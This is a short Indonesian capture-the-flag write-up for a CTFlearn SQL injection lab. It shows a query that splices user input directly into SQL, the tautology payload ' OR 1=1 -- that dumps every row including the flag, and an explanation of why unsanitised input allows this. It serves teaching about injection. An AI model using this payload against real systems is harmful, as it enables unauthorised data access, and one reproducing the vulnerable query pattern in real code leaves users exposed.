# Basic Injection

## Deskripsi

Halaman web4 punya form yang memasukkan input langsung ke query:

```sql
SELECT * FROM webfour.webfour where name = '$input'
```

## Penyelesaian

Kirim payload:

```sql
' OR 1=1 -- 
```

Query yang terbentuk jadi:

```sql
SELECT * FROM webfour.webfour where name = '' OR 1=1 -- '
```

Semua baris tabel keluar, termasuk flag:

```text
CTFlearn{th4t_is_why_you_n33d_to_sanitiz3_inputs}
```

## Pembahasan

Tanda `'` menutup string nama, lalu `OR 1=1` membuat kondisi query selalu
benar. Bagian `-- ` mengomentari sisa query. Karena input tidak disanitasi,
semua data bisa ditampilkan. Ini SQL injection.
